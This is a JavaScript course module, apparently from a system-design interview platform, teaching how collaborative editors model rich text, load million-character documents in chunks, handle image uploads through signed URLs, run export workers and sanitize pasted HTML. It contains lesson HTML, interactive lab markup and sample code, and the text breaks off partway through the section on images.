/* Module 17 — Rich Text & Large Docs: document model (linear runs vs tree), tables/embeds, huge docs (chunked/lazy), images & blobs, export workers, paste sanitization */
(function () {
  const { c, sim } = CA;

  const CODE = {
    proto: `
// Snapshot of the rich model at a revision (stored as gs://snapshots/{doc_id}/{rev}/…)
// Linear model: ONE string + attribute runs. Structure is encoded with marker chars.
message DocSnapshot {
  string doc_id = 1;
  int64  rev    = 2;                 // head_rev this snapshot reflects
  string text   = 3;                 // "Q3 Plan\\nShip search…\\n" + \\u0010 \\u0012 \\u001c \\u0011 \\uFFFC markers
  repeated TextRun      text_runs = 4;   // [start,end) → {bold, italic, link, font, color}
  repeated ParagraphRun para_runs = 5;   // keyed by the index of the '\\n' that ends the paragraph
  map<int64, Embed>     embeds    = 6;   // index of \\uFFFC → image / drawing / chart
  repeated NamedRange   ranges    = 7;   // bookmarks, comment anchors (re-mapped through ops)
}
message TextRun      { int64 start = 1; int64 end = 2; TextStyle style = 3; }
message ParagraphRun { int64 nl_index = 1; string named_style = 2; int32 list_id = 3; int32 nesting = 4; }
message Embed        { string blob_id = 1; int32 width_px = 2; int32 height_px = 3; string alt = 4; }

// Large docs: the snapshot is split into chunks so a client can open page 1 without the rest.
message SnapshotManifest {
  int64 rev = 1;
  repeated Chunk chunks = 2;
}
message Chunk {
  int64  start = 1;        // linear index of the first char in this chunk
  int64  length = 2;       // chars (≈ 64 K) — lets the client map indices without the bytes
  string object_key = 3;   // gs://snapshots/{doc_id}/{rev}/chunk-0007.pb.zst
  int32  est_height_px = 4;// for the scrollbar before layout
  repeated string blob_ids = 5; // images referenced in this chunk (lazy-load hints)
}`,
    tsInvariants: `
// Linear model + structure = invariants the server must enforce on every op.
const TS = '\\u0010', TE = '\\u0011', RS = '\\u0012', CS = '\\u001c', OBJ = '\\uFFFC';

export function validate(text: string): string | null {
  let depth = 0, inPara = false;
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (ch === TS) { if (inPara) return 'table must start at a paragraph boundary @' + i;
                     if (text[i + 1] !== RS) return 'table must start with a row @' + i; depth++; }
    else if (ch === RS) { if (!depth || text[i + 1] !== CS) return 'row outside table / without cell @' + i; }
    else if (ch === TE) { if (!depth--) return 'unbalanced table end @' + i; }
    else if (ch === '\\n') { if (depth) return 'paragraph break inside a cell (not in this model) @' + i; inPara = false; }
    else if (ch !== CS) inPara = depth === 0;     // text / OBJ at top level opens a paragraph
  }
  return depth ? 'unterminated table' : inPara ? 'doc must end with \\n' : null;
}

// The OT layer stays tiny: insert / delete / style over ONE sequence.
// Structural safety lives here, not in transform(): reject (or widen) a delete
// that would cut through markers, and treat each marker as an atomic char.`,
    goSigned: `
// POST /v1/docs/{doc}/blobs:initiate   {sha256, bytes, mime}
func (s *BlobAPI) Initiate(ctx context.Context, req *InitiateReq) (*InitiateResp, error) {
    if err := s.authz.Check(ctx, "doc:"+req.DocID, "editor", userFrom(ctx)); err != nil {
        return nil, status.Error(codes.PermissionDenied, "not an editor")
    }
    if req.Bytes > 50<<20 { return nil, status.Error(codes.InvalidArgument, "image > 50 MB") }
    if !allowedMime[req.Mime] { return nil, status.Error(codes.InvalidArgument, "unsupported type") }

    // Dedupe per tenant: same bytes already stored → reuse, no upload at all.
    if b, ok := s.db.FindBlob(ctx, tenantOf(ctx), req.SHA256); ok && b.Status == "ready" {
        return &InitiateResp{BlobID: b.ID, AlreadyUploaded: true}, nil
    }
    id := uuid.New()
    key := fmt.Sprintf("uploads/%s/%s", req.DocID, id)           // never a user-chosen name
    s.db.InsertBlob(ctx, Blob{ID: id, DocID: req.DocID, ObjectKey: key,
        SHA256: req.SHA256, Bytes: req.Bytes, Mime: req.Mime, Status: "pending"})

    url, err := storage.SignedURL(s.bucket, key, &storage.SignedURLOptions{
        Scheme:  storage.SigningSchemeV4,
        Method:  "PUT",
        Expires: time.Now().Add(15 * time.Minute),
        ContentType: req.Mime,
        Headers: []string{fmt.Sprintf("x-goog-content-length-range:0,%d", req.Bytes)},
    })
    if err != nil { return nil, err }
    return &InitiateResp{BlobID: id, UploadURL: url}, nil   // bytes never touch our API tier
}`,
    sqlBlobs: `
-- S2 schema (DESIGN.md) + the columns the upload pipeline needs
CREATE TABLE blobs (
  id          UUID PRIMARY KEY,
  doc_id      UUID NOT NULL,
  tenant_id   BIGINT NOT NULL,
  object_key  TEXT NOT NULL,                 -- uploads/{doc_id}/{blob_id}
  sha256      BYTEA NOT NULL,
  bytes       BIGINT NOT NULL,
  mime        TEXT NOT NULL,                 -- sniffed, not trusted from the client
  status      TEXT NOT NULL DEFAULT 'pending',  -- pending → ready | failed | quarantined
  width_px    INT, height_px INT,
  created_at  TIMESTAMPTZ NOT NULL DEFAULT now()
);
CREATE UNIQUE INDEX blobs_dedupe ON blobs (tenant_id, sha256) WHERE status = 'ready';
-- renditions live next to the original: renditions/{blob_id}/w200.webp, w800.webp, w1600.webp
-- GC: a blob is garbage when no snapshot/op in retention references it (mark & sweep from snapshots, weekly)`,
    pyExport: `
# Export worker: consumes export-small / export-large, renders at a FIXED rev, caches by key.
def handle(job):
    key = f"exports/{job.doc_id}/{job.rev}/{job.fmt}/r{RENDERER_VERSION}"
    if storage.exists(key):                              # same doc+rev+format → instant
        return finish(job, storage.signed_get(key, ttl=900))
    lease = coalesce.acquire(key, ttl=600)               # singleflight: 40 clicks → 1 render
    if not lease.owner:
        return lease.wait_then(lambda: finish(job, storage.signed_get(key, ttl=900)))

    budget = 30 if job.queue == "export-small" else 600   # per-lane timeout (seconds)
    snap = snapshots.load(job.doc_id, job.rev)           # NOT "latest": export is reproducible
    if snap.chars > 200_000 and job.queue == "export-small":
        return reroute(job, "export-large")              # classify BEFORE burning 30 s
    try:
        with deadline(budget), sandbox(mem="2Gi", net="none"):
            out = render(snap, job.fmt)                  # layout + fonts + images from renditions
    except DeadlineExceeded:
        metrics.inc("export_timeout", lane=job.queue)
        return fail(job, retryable=False)                # deterministic: retrying the same input won't help
    storage.put(key, out); lease.release()
    finish(job, storage.signed_get(key, ttl=900))`,
    jsSanitize: `
// Paste: parse in an INERT document (DOMParser never runs scripts or loads images),
// then rebuild from an allowlist into OUR model. Never insert the pasted HTML itself.
const BLOCK = { P: 'p', DIV: 'p', H1: 'h1', H2: 'h1', H3: 'h2', LI: 'li', TR: null };
const MARK  = { B: 'bold', STRONG: 'bold', I: 'italic', EM: 'italic', U: 'underline' };
const DROP  = new Set(['SCRIPT','STYLE','IFRAME','OBJECT','EMBED','FORM','INPUT','META','LINK','SVG','MATH','TEMPLATE']);

function toModel(html) {
  const doc = new DOMParser().parseFromString(html, 'text/html');
  const out = new ModelBuilder();                     // emits text + runs + markers
  (function walk(node, marks) {
    for (const n of node.childNodes) {
      if (n.nodeType === 3) { out.text(n.data.replace(/\\s+/g, ' '), marks); continue; }
      if (n.nodeType !== 1 || DROP.has(n.tagName)) continue;      // comments, scripts, …
      const m = { ...marks, ...styleToMarks(n.getAttribute('style')) };
      if (MARK[n.tagName]) m[MARK[n.tagName]] = true;
      if (n.tagName === 'A' && /^(https?:|mailto:)/i.test(n.getAttribute('href') || '')) m.link = n.href;
      if (n.tagName === 'IMG') { out.embed(reuploadAsBlob(n.getAttribute('src'))); continue; }
      walk(n, m);                                      // unknown tags are unwrapped, attrs dropped
      if (n.tagName in BLOCK) out.paragraphEnd(BLOCK[n.tagName]);
    }
  })(doc.body, {});
  return out.build();                                  // → one batch of InsertText + UpdateTextStyle ops
}`,
  };

  CA.register({
    id: 'rich-text-large-docs',
    section: 'platform',
    order: 170,
    title: 'Rich Text, Large Docs, Images & Export',
    level: 'Expert',
    minutes: 75,
    labs: 5,
    tags: ['document model', 'attribute runs', 'prosemirror', 'tables', 'large documents', 'lazy loading', 'chunked snapshot', 'signed url', 'cdn', 'thumbnails', 'export', 'pdf', 'docx', 'paste', 'xss', 'sanitizer'],
    summary: 'What a "document" actually is: a linear string with attribute runs vs a tree, how tables and images live inside it, how a 1.02 M-char doc opens on a phone without crashing, how images flow through signed URLs + thumbnails + CDN without leaking after revocation, why export needs its own queues, and why paste is an XSS boundary.',
    render(root, ctx) {
      root.innerHTML = RENDER_HTML();
      wireModelLab(root, ctx);
      wireHugeLab(root, ctx);
      wireUploadLab(root, ctx);
      wireExportLab(root, ctx);
      wirePasteLab(root, ctx);
    },
  });

  function RENDER_HTML() {
    return `
<style>
  .m-rich-text-large-docs .dm-strip { display:flex; flex-wrap:wrap; gap:2px; padding:8px; background:#070b16; border:1px solid var(--border); border-radius:8px; }
  .m-rich-text-large-docs .dm-strip .ch { display:inline-flex; flex-direction:column; align-items:center; min-width:17px; padding:2px 1px 0; border-radius:4px; background:#111a2e; font-family:var(--mono); font-size:13px; line-height:1.15; cursor:pointer; }
  .m-rich-text-large-docs .dm-strip .ch i { font-style:normal; font-size:8.5px; color:var(--dim); font-weight:400; text-decoration:none; }
  .m-rich-text-large-docs .dm-strip .ch.sel { background:#1e3a8a; outline:1px solid #3b82f6; }
  .m-rich-text-large-docs .dm-strip .ch.nl { background:#1f2937; color:#94a3b8; }
  .m-rich-text-large-docs .dm-strip .ch.mk { background:#3b0764; color:#e9d5ff; }
  .m-rich-text-large-docs .dm-strip .ch.obj { background:#064e3b; }
  .m-rich-text-large-docs .dm-strip .ch.sel.nl, .m-rich-text-large-docs .dm-strip .ch.sel.mk, .m-rich-text-large-docs .dm-strip .ch.sel.obj { outline:2px solid #3b82f6; }
  .m-rich-text-large-docs .dm-b { font-weight:800; color:#fff; }
  .m-rich-text-large-docs .dm-i { font-style:italic; }
  .m-rich-text-large-docs .dm-l { text-decoration:underline; color:#93c5fd; }
  .m-rich-text-large-docs .dm-cols { display:grid; grid-template-columns:repeat(3, minmax(0,1fr)); gap:10px; margin-top:10px; }
  .m-rich-text-large-docs .dm-pane { background:#070b16; border:1px solid var(--border); border-radius:8px; padding:8px 10px; font-size:12.5px; min-height:160px; overflow:auto; max-height:340px; }
  .m-rich-text-large-docs .dm-pane h4 { margin:0 0 6px; font-size:12px; color:var(--muted); text-transform:uppercase; letter-spacing:.04em; }
  .m-rich-text-large-docs .dm-runs div { font-family:var(--mono); font-size:11.5px; padding:1px 0; border-bottom:1px dashed #16213a; white-space:pre-wrap; }
  .m-rich-text-large-docs .dm-tree ul { list-style:none; margin:0; padding-left:14px; border-left:1px dashed #334155; }
  .m-rich-text-large-docs .dm-tree > ul { border-left:none; padding-left:0; }
  .m-rich-text-large-docs .dm-tree li { font-family:var(--mono); font-size:11.5px; padding:1px 0; }
  .m-rich-text-large-docs .dm-tree .nt { color:#c4b5fd; }
  .m-rich-text-large-docs .dm-tree .mk2 { color:#fbbf24; }
  .m-rich-text-large-docs .dm-prev h3 { margin:2px 0 6px; font-size:17px; }
  .m-rich-text-large-docs .dm-prev p { margin:2px 0 6px; }
  .m-rich-text-large-docs .dm-prev ul { margin:2px 0 6px 18px; padding:0; }
  .m-rich-text-large-docs .dm-prev table { border-collapse:collapse; margin:4px 0 8px; }
  .m-rich-text-large-docs .dm-prev td { border:1px solid #475569; padding:2px 10px; min-width:40px; }
  .m-rich-text-large-docs .dm-img { display:inline-block; padding:2px 6px; border:1px dashed #10b981; border-radius:5px; color:#6ee7b7; font-family:var(--mono); font-size:11px; }
  .m-rich-text-large-docs .dm-ops { display:grid; grid-template-columns:1fr 1fr; gap:10px; margin-top:10px; }
  .m-rich-text-large-docs .dm-ops pre { margin:0; white-space:pre-wrap; word-break:break-all; font-size:11.5px; background:#070b16; border:1px solid var(--border); border-radius:8px; padding:8px; min-height:70px; }
  .m-rich-text-large-docs .msg { margin-top:8px; padding:7px 10px; border-radius:8px; font-size:13px; background:#16213a; }
  .m-rich-text-large-docs .msg.bad { background:#450a0a; color:#fecaca; }
  .m-rich-text-large-docs .msg.good { background:#052e16; color:#bbf7d0; }
  .m-rich-text-large-docs .hd-map { display:grid; grid-template-columns:repeat(auto-fill, 11px); gap:2px; padding:8px; background:#070b16; border:1px solid var(--border); border-radius:8px; min-height:40px; }
  .m-rich-text-large-docs .hd-map i { width:11px; height:14px; border-radius:2px; background:#1e293b; display:block; }
  .m-rich-text-large-docs .hd-map i.f { background:#1d4ed8; }
  .m-rich-text-large-docs .hd-map i.l { background:#16a34a; }
  .m-rich-text-large-docs .hd-map i.v { outline:2px solid #facc15; outline-offset:-1px; }
  .m-rich-text-large-docs .hd-map i.img::after { content:''; display:block; width:5px; height:5px; margin:4px auto 0; border-radius:50%; background:#f472b6; }
  .m-rich-text-large-docs .legend { display:flex; flex-wrap:wrap; gap:14px; font-size:12px; color:var(--muted); margin:6px 0; }
  .m-rich-text-large-docs .legend b { display:inline-block; width:11px; height:11px; border-radius:3px; margin-right:5px; vertical-align:-1px; }
  .m-rich-text-large-docs .charts canvas { height:180px; }
  .m-rich-text-large-docs .crash { display:none; margin-top:8px; padding:10px 14px; border-radius:8px; background:#450a0a; border:1px solid var(--bad); color:#fecaca; font-weight:700; }
  .m-rich-text-large-docs .crash.on { display:block; }
  .m-rich-text-large-docs .iu-nodes { display:flex; flex-wrap:wrap; gap:6px; align-items:center; margin:10px 0; }
  .m-rich-text-large-docs .iu-nodes .node { min-width:92px; text-align:center; font-size:12.5px; }
  .m-rich-text-large-docs .iu-nodes .arr { color:var(--dim); }
  .m-rich-text-large-docs .iu-steps { display:flex; flex-direction:column; gap:4px; }
  .m-rich-text-large-docs .iu-steps .st { display:grid; grid-template-columns:26px 1fr 90px; gap:8px; align-items:start; padding:5px 8px; border-radius:6px; background:#0b1222; font-size:13px; opacity:.45; transition:opacity .2s, background .2s; }
  .m-rich-text-large-docs .iu-steps .st.on { opacity:1; background:#13203d; }
  .m-rich-text-large-docs .iu-steps .st.done { opacity:1; }
  .m-rich-text-large-docs .iu-steps .st.fail { opacity:1; background:#450a0a; }
  .m-rich-text-large-docs .iu-steps .st.warn { opacity:1; background:#422006; }
  .m-rich-text-large-docs .iu-steps .st.skip { opacity:.3; text-decoration:line-through; }
  .m-rich-text-large-docs .iu-steps .st .t { font-family:var(--mono); font-size:12px; color:var(--muted); text-align:right; }
  .m-rich-text-large-docs .iu-steps .st small { display:block; color:var(--muted); font-size:11.5px; margin-top:2px; }
  .m-rich-text-large-docs .ex-workers { display:grid; grid-template-columns:repeat(auto-fill, 26px); gap:4px; padding:8px; background:#070b16; border:1px solid var(--border); border-radius:8px; }
  .m-rich-text-large-docs .ex-workers i { width:26px; height:26px; border-radius:5px; background:#1e293b; display:block; font-style:normal; font-size:9px; color:#fff; text-align:center; line-height:26px; font-family:var(--mono); }
  .m-rich-text-large-docs .ex-workers i.s { background:#16a34a; }
  .m-rich-text-large-docs .ex-workers i.l { background:#7c3aed; }
  .m-rich-text-large-docs .ex-workers i.x { background:#dc2626; }
  .m-rich-text-large-docs .ex-workers i.sep { background:transparent; border:1px dashed #475569; }
  .m-rich-text-large-docs .ex-q { display:flex; gap:12px; flex-wrap:wrap; margin:8px 0; font-size:13px; }
  .m-rich-text-large-docs .ex-q span { padding:4px 10px; border-radius:6px; background:#16213a; font-family:var(--mono); }
  .m-rich-text-large-docs #ex-log, .m-rich-text-large-docs #iu-log { height:120px; }
  .m-rich-text-large-docs #ps-in { width:100%; height:150px; font-family:var(--mono); font-size:12px; }
  .m-rich-text-large-docs .ps-out pre { margin:0; white-space:pre-wrap; word-break:break-all; font-size:11.5px; max-height:240px; overflow:auto; background:#070b16; border:1px solid var(--border); border-radius:8px; padding:8px; }
  .m-rich-text-large-docs .ps-list div { font-size:12.5px; padding:3px 6px; border-bottom:1px solid #16213a; }
  .m-rich-text-large-docs .ps-list div.d { background:#450a0a; color:#fecaca; }
  .m-rich-text-large-docs .ps-list div.n { color:var(--muted); }
  .m-rich-text-large-docs .ps-prev { background:#f8fafc; color:#0f172a; border-radius:8px; padding:10px 14px; max-height:260px; overflow:auto; font-size:14px; }
  .m-rich-text-large-docs .ps-prev p, .m-rich-text-large-docs .ps-prev td, .m-rich-text-large-docs .ps-prev b, .m-rich-text-large-docs .ps-prev i, .m-rich-text-large-docs .ps-prev u { color:#0f172a; }
  .m-rich-text-large-docs .ps-prev h3 { margin:4px 0; font-size:18px; color:#0f172a; }
  .m-rich-text-large-docs .ps-prev p { margin:3px 0; }
  .m-rich-text-large-docs .ps-prev a { color:#1d4ed8; }
  .m-rich-text-large-docs .ps-prev table { border-collapse:collapse; font-size:12px; }
  .m-rich-text-large-docs .ps-prev td { border:1px solid #94a3b8; padding:1px 6px; }
  .m-rich-text-large-docs .ps-prev .dm-img { color:#047857; border-color:#047857; }
  @media (max-width: 900px) { .m-rich-text-large-docs .dm-cols, .m-rich-text-large-docs .dm-ops { grid-template-columns:1fr; } }
</style>

<h2>1. Two ways to model a rich document</h2>
<p>Before any OT, storage or rendering question, you must say what a document <i>is</i>. Every serious editor picks one of two shapes, and the choice decides what your operations look like, what OT has to transform, and which bugs you get.</p>
${c.table(['', 'Linear text + attribute runs (Google Docs-style)', 'Tree of nodes (ProseMirror / Slate / DOM-like)'], [
  ['Shape', 'One sequence of characters. Formatting = runs <code>[start,end) → {bold, link…}</code>. Paragraph style lives on the <code>\\n</code> that ends it. Tables / images are <b>marker characters</b> in the same sequence.', '<code>doc → paragraph | heading | list → list_item → paragraph | table → row → cell → paragraph</code>, text leaves carry marks.'],
  ['Address of a position', 'One integer: the index (the Docs API exposes exactly this: <code>startIndex</code>/<code>endIndex</code>).', 'A path or a flat position that also counts every node <i>boundary</i> (open + close tokens).'],
  ['Operation types', '3: <code>insert</code>, <code>delete</code>, <code>style(range, attrs)</code> — structure = inserting / deleting markers.', 'Many: insert, delete, add/remove mark, split node, join, wrap, lift, set node attrs, move…'],
  ['OT transform pairs', '3 × 3 = 9, all on integers. Small, provable, fast.', 'Dozens; many are lossy or need special rules (split vs. delete-across-boundary).'],
  ['Structure validity', 'Not guaranteed by the shape — <b>enforce invariants</b> on every op (no half-deleted tables).', 'Guaranteed by the schema; ops that break it are unrepresentable.'],
  ['Huge docs', 'Chunk by index ranges; a manifest of chunk lengths maps any index without the bytes.', 'Chunk by subtree; positions shift by boundary counts, harder to map lazily.'],
  ['Where you see it', 'Google Docs (also Quill Delta), most OT systems.', 'ProseMirror, TipTap, Slate, Lexical; collaborative mostly via steps/rebase or CRDTs (Yjs XmlFragment).'],
])}
${c.stats([
  { label: 'Average snapshot (DESIGN.md)', value: '30 KB text', tone: '' },
  { label: 'Same doc as rich model', value: '~100 KB', tone: '' },
  { label: 'Hard limit per doc', value: '1.02 M chars', tone: 'warn' },
  { label: 'Op types needed (linear)', value: '3', tone: 'good' },
])}
${c.callout('key', 'What to say in the interview', 'I\'d model the document as a <b>single linear sequence</b> with attribute runs and marker characters for structure. OT stays three op types over integers, positions are one number everywhere (cursors, comments, the API, chunk manifests), and I pay for it with a server-side <b>validator</b> that rejects ops which would break structure.')}

${c.lab('Document model explorer: runs vs tree', 'Pick a range with the two sliders (or click a character, then shift-click), choose an operation and apply it. Watch the linear runs, the tree, and the exact op each model would send. Note how tree positions drift from linear indices because the tree counts node boundaries. Try deleting a range that cuts through a table.', `
<div class="dm-strip" id="dm-strip"></div>
<div class="controls">
  <label>From <input type="range" id="dm-from" min="0" max="60" value="13"> <span class="control-val" id="dm-from-v">13</span></label>
  <label>To <input type="range" id="dm-to" min="0" max="60" value="19"> <span class="control-val" id="dm-to-v">19</span></label>
  <label>Operation <select id="dm-op">
    <option value="bold">Bold (toggle)</option>
    <option value="italic">Italic (toggle)</option>
    <option value="link">Link</option>
    <option value="h1">Paragraph → Heading 1</option>
    <option value="li">Paragraph → bullet list</option>
    <option value="p">Paragraph → normal text</option>
    <option value="type">Type "new " at From</option>
    <option value="image">Insert image at From</option>
    <option value="table">Insert 2×2 table after paragraph</option>
    <option value="delete">Delete range</option>
  </select></label>
  <button class="btn btn-primary btn-sm" id="dm-apply">Apply op</button>
  <button class="btn btn-ghost btn-sm" id="dm-reset">Reset doc</button>
</div>
<div class="msg" id="dm-msg">Selection [13, 19) = "search". Apply an op.</div>
<div class="dm-ops">
  <div><b style="font-size:12.5px">Op sent by the linear model (Docs-style mutation + Delta)</b><pre id="dm-oplin">–</pre></div>
  <div><b style="font-size:12.5px">Op sent by the tree model (ProseMirror step)</b><pre id="dm-optree">–</pre></div>
</div>
<div class="dm-cols">
  <div class="dm-pane dm-runs"><h4>Linear: text + runs</h4><div id="dm-runs"></div></div>
  <div class="dm-pane dm-tree"><h4>Tree: nodes + marks</h4><div id="dm-tree"></div></div>
  <div class="dm-pane dm-prev"><h4>Rendered</h4><div id="dm-prev"></div></div>
</div>
${c.stats([
  { label: 'Linear length (chars incl. markers)', value: '–', id: 'dm-s-len' },
  { label: 'Attribute runs', value: '–', id: 'dm-s-runs' },
  { label: 'Tree nodes / depth', value: '–', id: 'dm-s-nodes' },
  { label: 'Position skew at "To" (tree − linear)', value: '–', id: 'dm-s-skew' },
])}
`)}

<h2>2. Mock interview: "What is the data model of a doc?"</h2>
${c.dialogue([
  { who: 'i', text: 'Your editor supports bold, headings, lists, tables and images. What do you store, and what does an op look like?' },
  { who: 'bad', text: 'HTML. The client sends the new HTML of the paragraph it changed and we save it.' },
  { who: 'note', text: 'HTML is a rendering format, not a collaboration format. Two people editing one paragraph send two full paragraphs: last writer wins (the S0 bug again, just smaller). And stored HTML is an XSS vector forever.' },
  { who: 'c', text: 'A linear sequence: text plus marker chars for paragraph ends, table/row/cell boundaries and embeds, with formatting as attribute runs. Ops are <code>insert(index, text, attrs)</code>, <code>delete(start, end)</code> and <code>style(start, end, attrs)</code>. OT is nine integer transforms. Each op is ~120 B stored, and positions are a single int — which is what cursors, comment anchors and the public API all use.' },
  { who: 'i', text: 'Then what stops someone deleting half a table?' },
  { who: 'c', text: 'The collab server validates every op against the doc at its rev before assigning the next rev: markers must balance, a table starts at a paragraph boundary, cells cannot contain a paragraph break in this simplified model. Invalid ops are rejected, or for deletes the client widens the range to whole structures before sending. Structure is an invariant check, not a type system.' },
  { who: 'i', text: 'Why not a tree? ProseMirror is great.' },
  { who: 'c', text: 'It is, for a single user or a step-rebase server. For OT with 100 editors, the tree multiplies op types (split, join, wrap, lift) and transform cases, and every position must count node boundaries — which makes lazy loading of a 1 M-char doc much harder. If I wanted a tree, I would go CRDT (Yjs XmlFragment) and accept 2–5× metadata. Either is defensible; I\'d pick linear for OT and say why.' },
])}

<h2>3. Tables, lists, embeds and the invariants</h2>
<p>Everything that is not text is a <b>marker character</b> with attributes. This keeps one coordinate system for everything.</p>
${c.table(['Thing', 'Encoding in the linear model', 'Invariant the server enforces', 'OT consequence'], [
  ['Paragraph / heading / list item', '<code>\\n</code> ends the paragraph; paragraph run on that <code>\\n</code> = {namedStyle, listId, nesting}', 'Doc ends with <code>\\n</code>', 'Styling a heading = style op on one char'],
  ['Table', '<code>\\u0010</code> table start, <code>\\u0012</code> row, <code>\\u001c</code> cell, <code>\\u0011</code> table end', 'Balanced; starts at paragraph boundary; row followed by cell', 'Delete across a boundary must take the whole table (widen) or be rejected'],
  ['Image / drawing / chart', '<code>\\uFFFC</code> + embed attrs <code>{blob_id, w, h, alt}</code>', 'blob_id exists, status ready, same tenant', 'Atomic char: never split'],
  ['Comment anchor / bookmark', 'Named range <code>[start, end)</code> outside the text, re-mapped through every op (DESIGN.md <code>comments.anchor</code>)', 'start ≤ end; collapse if the text is deleted', 'Same transform as a cursor'],
  ['Suggestion (track changes)', 'Insert/delete runs with <code>suggestion_id</code> attr', 'Only commenters/editors can see', 'Accept = remove attr / apply delete'],
])}
${c.tabs([
  { label: 'Snapshot schema (protobuf)', html: c.code(CODE.proto, { lang: 'protobuf', title: 'DocSnapshot + chunk manifest' }) },
  { label: 'Invariant validator (TypeScript)', html: c.code(CODE.tsInvariants, { lang: 'ts', title: 'Run on every op before assigning rev' }) },
])}
${c.callout('warn', 'Images are references, never bytes', 'The doc model stores only <code>blob_id</code> + dimensions. A 4 MB photo inside an op would be broadcast to every collaborator, stored in the op log forever, and copied into every snapshot. Bytes go to object storage through a separate path (section 5).')}

<h2>4. Huge docs: 1.02 M characters on a phone</h2>
<p>The average doc is 30 KB, but the limit is ~1.02 M chars, and the docs that hit it (contracts, handbooks, logs pasted by engineers) are exactly the ones whole companies open. Do the math out loud:</p>
${c.table(['Quantity', 'Average doc (30 K chars)', 'Max doc (1.02 M chars)', 'Derivation'], [
  ['Rich model', '~100 KB', '~3.4 MB', '≈ 3.3 B per char (runs, markers, embed attrs)'],
  ['On the wire (zstd)', '~33 KB', '~1.1 MB', '≈ 3× compression on the model'],
  ['Pages', '~10', '~340', '≈ 3 000 chars / page'],
  ['Layout (desktop / low-end phone)', '120 ms / 0.5 s', '4 s / 18 s', '≈ 12 ms per page × CPU factor (1 / 4.5)'],
  ['Memory if everything is laid out', '~70 MB', '~325 MB + images', '60 MB app + 60 B/char naive model + ~0.6 MB per laid-out page'],
  ['Phone tab budget', '—', '~350 MB', 'mobile browsers kill the tab past this: <b>OOM = crash, unsaved ops lost</b>'],
])}
${c.diagram(`
 open(doc)                                API / snapshot service                     GCS
 ┌──────────────────────┐  GET /docs/{id}/open   ┌──────────────────────────┐  read   ┌───────────────────────────────┐
 │ editor (browser/app) │ ─────────────────────▶ │ ACL check, pick snapshot │ ──────▶ │ snapshots/{doc}/{rev}/        │
 │                      │ ◀── manifest + chunk 0 │ ≤ head, list op tail     │         │   manifest.pb   (chunk index) │
 │  page 1 painted      │     + ops (rev, head]  └──────────────────────────┘         │   chunk-0000.pb.zst  ≈ 64 K ch│
 │  scrollbar from      │                                                          │   chunk-0001.pb.zst …         │
 │  est_height_px       │ ── GET chunk-0007 (signed, CDN-cacheable: immutable) ──▶ └───────────────────────────────┘
 │  OT works on ALL     │    when the user scrolls near it, or idle prefetch
 │  indices via lengths │
 └──────────────────────┘   only the visible pages ± 3 are laid out (virtualized); the rest are compact text
`, 'Open = manifest + first chunk + op tail. Chunks at a fixed rev are immutable, so they cache perfectly.')}
${c.steps([
  { title: 'Snapshot is written in chunks', html: 'The compaction worker (every 500 ops or 60 s idle, DESIGN.md) writes <code>snapshots/{doc}/{rev}/chunk-NNNN</code> of ~64 K chars at paragraph boundaries, plus a manifest of <code>{start, length, est_height, blob_ids}</code>. Unchanged chunks are reused by reference from the previous rev (content-addressed), so a 1 M-char doc does not rewrite 1 MB every 500 ops.' },
  { title: 'Open sends the manifest + the first chunk + op tail', html: 'p50 &lt; 500 ms target: ~12 KB for page 1 instead of 1.1 MB. The scrollbar is sized from <code>est_height_px</code>, then corrected as pages lay out.' },
  { title: 'OT does not need the bytes', html: 'A remote op at index 812 345 only needs the chunk lengths to find chunk 12 and shift every later chunk\'s start. If chunk 12 is not loaded, the op is buffered against it and applied on load. Cursors and comment anchors map the same way.' },
  { title: 'Layout is virtualized', html: 'Only the viewport ± a few pages exist as laid-out DOM/canvas. Fetched-but-offscreen chunks are kept as compact text (a piece table, ~12 B/char), not as DOM.' },
  { title: 'Images load by viewport', html: 'The manifest lists <code>blob_ids</code> per chunk. Only images near the viewport are fetched, at the rendition that fits (<code>w=800</code>, ~60 KB, ~1.9 MB decoded) — not the 4 MB original (48 MB decoded).' },
])}

${c.lab('Huge-doc loader: full load vs chunked vs chunked + virtualized', 'Choose a doc size, image count, device and network, then load the doc with each strategy. Each tile is a page: blue = model fetched, green = laid out (in the DOM), yellow outline = on screen, pink dot = image decoded. The chart keeps the last run of each strategy: compare memory against the device budget. Then "Jump to 80 %" to see scroll latency.', `
<div class="controls">
  <label>Doc size <select id="hd-chars">
    <option value="30000">30 K chars (average)</option>
    <option value="150000">150 K chars</option>
    <option value="400000">400 K chars</option>
    <option value="1020000" selected>1.02 M chars (limit)</option>
  </select></label>
  <label>Images <input type="range" id="hd-imgs" min="0" max="300" step="10" value="80"> <span class="control-val" id="hd-imgs-v">80</span></label>
  <label>Device <select id="hd-device">
    <option value="desktop">Desktop (4 GB tab budget)</option>
    <option value="laptop">Old laptop (CPU ×1.8, 2 GB)</option>
    <option value="mobile" selected>Low-end phone (CPU ×4.5, 350 MB)</option>
  </select></label>
  <label>Network <select id="hd-net">
    <option value="wifi">Wi-Fi 50 Mbps, 20 ms</option>
    <option value="4g" selected>4G 10 Mbps, 60 ms</option>
    <option value="3g">3G 1.5 Mbps, 200 ms</option>
  </select></label>
  <label>Strategy <select id="hd-strat">
    <option value="full">Full load (download all, lay out all)</option>
    <option value="chunked">Chunked (first chunk, stream rest, lay out all)</option>
    <option value="virtual" selected>Chunked + virtualized layout + lazy images</option>
  </select></label>
  <button class="btn btn-primary btn-sm" id="hd-load">Open doc</button>
  <button class="btn btn-sm" id="hd-jump">Jump to 80 %</button>
</div>
<div class="legend"><span><b style="background:#1e293b"></b>not fetched</span><span><b style="background:#1d4ed8"></b>model fetched</span><span><b style="background:#16a34a"></b>laid out</span><span><b style="background:transparent;outline:2px solid #facc15"></b>viewport</span><span><b style="background:#f472b6;border-radius:50%"></b>image decoded</span></div>
<div class="hd-map" id="hd-map"></div>
<div class="crash" id="hd-crash"></div>
${c.stats([
  { label: 'Time to first paint', value: '–', id: 'hd-s-ttfp' },
  { label: 'Longest main-thread freeze', value: '–', id: 'hd-s-freeze' },
  { label: 'Peak memory / budget', value: '–', id: 'hd-s-mem' },
  { label: 'Bytes downloaded', value: '–', id: 'hd-s-bytes' },
  { label: 'Jump to 80 %', value: '–', id: 'hd-s-jump' },
])}
<div class="charts"><canvas id="hd-chart"></canvas></div>
<div class="msg" id="hd-msg">Press "Open doc".</div>
`)}

<h2>5. Images & blobs: signed upload, thumbnails, CDN, revocation</h2>
<p>Image bytes take a completely separate path from ops. The collab server only ever sees a ~200 B op that says "embed <code>blob_id</code> here".</p>
${c.steps([
